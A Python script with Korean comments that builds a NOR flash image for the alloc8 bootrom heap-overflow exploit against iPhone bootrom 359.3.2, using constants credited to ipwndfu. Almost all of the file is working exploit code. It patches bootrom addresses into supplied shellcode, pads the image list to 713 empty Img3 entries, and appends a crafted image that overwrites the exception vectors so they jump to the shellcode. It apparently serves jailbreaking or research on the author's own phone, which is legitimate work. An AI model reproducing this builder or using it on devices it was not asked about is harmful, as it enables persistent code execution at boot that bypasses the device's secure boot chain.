#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-3.0-or-later
"""alloc8 덧씌우기 — 교체본 NOR 에 alloc8 힙 넘침을 얹는다.

mknor.py 가 만든 1MB 교체본(illb·ibot 이 평문 패치본·로더로 바뀐 것)에
alloc8 셸코드·빈 이미지 713개·특수 이미지를 더해 최종 NOR 상을 낸다.

  python3 -I nor/alloc8.py <교체본.bin> <셸코드.bin> <결과.bin>

부트롬 359.3.2 전용이다(이 폰의 버전).
"""
import os
import struct
import sys

NOR_SIZE = 0x100000

# 부트롬 359.3.2 상수 (ipwndfu alloc8.py 에서 가져옴)
CONSTANTS = [
    0x84034000,  #  1 - MAIN_STACK_ADDRESS
         0x544,  #  2 - clean_invalidate_data_cache
    0x84024020,  #  3 - gNorImg3List
        0x1ccd,  #  4 - free
        0x3ca9,  #  5 - exit_critical_section
        0x4525,  #  6 - home_button_pressed
        0x4515,  #  7 - power_button_pressed
        0x44e9,  #  8 - cable_connected
    0x696c6c62,  #  9 - ILLB_MAGIC
        0x1f77,  # 10 - get_nor_image
    0x84000000,  # 11 - LOAD_ADDRESS
       0x24000,  # 12 - MAX_SIZE
        0x3971,  # 13 - jump_to
        0x38a9,  # 14 - usb_create_serial_number_string
        0x8e85,  # 15 - strlcat
        0x34a5,  # 16 - usb_wait_for_image
    0x84024228,  # 17 - gLeakingDFUBuffer
    0x65786563,  # 18 - EXEC_MAGIC
        0x1f81,  # 19 - memz_create
        0x1fa9,  # 20 - memz_destroy
    0x696d6733,  # 21 - IMG3_STRUCT_MAGIC
    0x4d656d7a,  # 22 - MEMZ_STRUCT_MAGIC
        0x1fed,  # 23 - image3_create_struct
        0x265d,  # 24 - image3_load_continue
        0x2783,  # 25 - image3_load_fail
]

EXCEPTIONS = [0x5628, 0x5638]  # 359.3.2 의 예외 처리기 주소
SHELLCODE_ADDRESS = 0x84026214 + 1  # Thumb 비트
MAX_SHELLCODE_LENGTH = 460
NOR_READ_SIZE = 4096


def empty_img3(size):
    """alloc8 이 힙을 채우는 빈 Img3."""
    assert size >= 20
    return struct.pack("<4sIII4s", b"3gmI", size, 0, 0, b"orez") + b"\x00" * (size - 20)


def parse_nor(dump):
    """NOR 사본을 parts·images 로 나눈다(nor.py NorData 의 py3 판)."""
    assert len(dump) == NOR_SIZE

    img2_magic, block_size, _, fw_block, fw_count = struct.unpack_from("<4s4I", dump, 0)
    assert img2_magic == b"IMG2" or img2_magic == b"2GMI", img2_magic

    fw_offset = block_size * fw_block
    fw_length = block_size * fw_count

    parts = [
        dump[0:52],                                           # 0: 머리(CRC 포함)
        dump[52:512],                                         # 1: 예약(셸코드 자리)
        dump[512:fw_offset],                                  # 2: SCfg
        dump[fw_offset:fw_offset + fw_length],                # 3: 펌웨어
        dump[fw_offset + fw_length:],                         # 4: 나머지(NVRAM 등)
    ]

    images = []
    offset = 0
    while offset + 8 <= fw_length:
        magic, size = struct.unpack_from("<4sI", parts[3], offset)
        if magic != b"3gmI" or size == 0:
            break
        images.append(parts[3][offset:offset + size])
        offset += size

    return parts, images, block_size, fw_length


def apply_alloc8(parts, images, block_size, fw_length, shellcode_bin):
    """alloc8 덧씌우기를 적용한다."""
    # 1) 셸코드 자리(parts[1])가 비어 있는지 확인
    if any(b != 0 for b in parts[1]):
        raise ValueError("parts[1] 이 비어 있지 않다 — 이미 alloc8 이 적용돼 있거나 다른 데이터가 있다")
    assert len(images) < 32, f"이미지가 {len(images)}개로 너무 많다(기대: < 32)"

    shellcode = shellcode_bin
    assert len(shellcode) <= MAX_SHELLCODE_LENGTH, f"셸코드가 {len(shellcode)}B 로 너무 크다"

    # 2) 셸코드의 자리표(0xBAD00001~)를 실제 상수로 바꾼다
    placeholders_offset = len(shellcode) - 4 * len(CONSTANTS)
    for i in range(len(CONSTANTS)):
        off = placeholders_offset + 4 * i
        value = struct.unpack_from("<I", shellcode, off)[0]
        assert value == 0xBAD00001 + i, f"셸코드 자리표 [{i+1}] 이 0x{value:08x} 이다(기대 0x{0xBAD00001+i:08x})"

    patched_sc = (
        shellcode[:placeholders_offset]
        + struct.pack("<%dI" % len(CONSTANTS), *CONSTANTS)
        + b"\x00" * (MAX_SHELLCODE_LENGTH - len(shellcode))
    )
    parts[1] = patched_sc

    # 3) 빈 이미지를 713개까지 채운다
    while len(images) < 713:
        images.append(empty_img3(block_size))

    # 4) 714번째: 4096바이트 블록 끝에 맞추기
    total = sum(len(im) for im in images)
    pad_size = NOR_READ_SIZE - (total % NOR_READ_SIZE)
    if pad_size < 20:
        pad_size += NOR_READ_SIZE
    images.append(empty_img3(pad_size))

    # 5) 715번째: 주소 0x8 에 복사될 특수 이미지(예외 처리기 덮어쓰기)
    override = empty_img3(52)[:40] + struct.pack("<4I", SHELLCODE_ADDRESS, 0, *EXCEPTIONS)
    images.append(override)

    return parts, images


def dump_nor(parts, images, fw_length):
    """parts·images 를 1MB NOR 로 직렬화한다."""
    all_images = b"".join(images)
    assert len(all_images) <= fw_length, f"이미지가 펌웨어 영역({fw_length})을 넘는다: {len(all_images)}"
    all_images += b"\xff" * (fw_length - len(all_images))
    dump = parts[0] + parts[1] + parts[2] + all_images + parts[4]
    assert len(dump) == NOR_SIZE
    return dump


def main(argv):
    if len(argv) != 3:
        sys.exit(__doc__)
    nor_path, sc_path, out_path = argv

    nor = open(nor_path, "rb").read()
    assert len(nor) == NOR_SIZE, "입력이 1MB 가 아니다"

    shellcode = bytearray(open(sc_path, "rb").read())

    parts, images, block_size, fw_length = parse_nor(bytearray(nor))
    parts, images = apply_alloc8(parts, images, block_size, fw_length, shellcode)
    result = dump_nor(parts, images, fw_length)

    if os.path.exists(out_path):
        os.unlink(out_path)
    with os.fdopen(os.open(out_path, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600), "wb") as f:
        f.write(result)
    print(f"{out_path}: {len(result):,}B (alloc8 덧씌우기 완료, 이미지 {len(images)}개)")


if __name__ == "__main__":
    main(sys.argv[1:])
